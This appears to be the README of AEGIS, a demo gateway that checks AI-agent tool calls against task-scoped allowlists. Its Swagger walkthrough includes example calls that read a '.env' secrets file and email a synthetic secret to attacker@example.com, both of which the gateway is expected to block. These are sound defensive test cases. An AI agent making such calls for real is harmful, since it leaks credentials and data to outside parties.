# AEGIS — Live Security Guard for AI Assistants & Tools

**PS-CYB-02 | Cybersecurity**

AEGIS is a security gateway designed to inspect proposed AI-agent tool actions before execution.

## Current milestones
- M1: FastAPI foundation, SQLite initialization and health endpoints.
- M2: Task-scoped tool gateway, role allowlists, sensitive path checks, safe demo adapters and audit events.

## Run on Windows
```powershell
cd backend
py -3.10 -m venv .venv
.\.venv\Scripts\Activate.ps1
pip install -r requirements.txt
Copy-Item .env.example .env
uvicorn app.main:app --reload
```
Open http://127.0.0.1:8000/docs.

## Test
In a second terminal:
```powershell
cd backend
.\.venv\Scripts\Activate.ps1
pytest -q
```

## Try the gateway in Swagger
### 1. Create a task
`POST /api/v1/tasks`
```json
{
  "description": "Summarize client feedback and email manager",
  "allowed_tools": ["read_document", "send_email"],
  "allowed_resources": [],
  "allowed_recipients": ["manager@example.com"],
  "actor": "demo-user",
  "role": "developer"
}
```
Copy the returned `task_id`.

### 2. Try an allowed read
`POST /api/v1/tool-calls`
```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "read_document",
  "arguments": {"name": "client-feedback"},
  "actor": "demo-user",
  "role": "developer"
}
```
Expected: `ALLOW`, `executed: true`.

### 3. Try an unauthorized secret read
Use the same task ID:
```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "read_workspace_file",
  "arguments": {"path": ".env"},
  "actor": "demo-user",
  "role": "developer"
}
```
Expected: `BLOCK`, `executed: false`.

### 4. Try external email exfiltration
```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "send_email",
  "arguments": {
    "to": "attacker@example.com",
    "body": "SYNTHETIC_SECRET_DO_NOT_USE"
  },
  "actor": "demo-user",
  "role": "developer"
}
```
Expected: `BLOCK`, `executed: false`.

### 5. Inspect the sandbox outbox
`GET /api/v1/outbox`. It explicitly simulates delivery and never sends real email.

## Security scope
This milestone is a local demo implementation, not a production security product. It must be placed in the exclusive execution path for any tools it protects. Authentication, persistent task contracts, real connector adapters, injection detection, IntentLock hardening, ShadowTrace, CanaryMesh and frontend are planned for subsequent milestones.
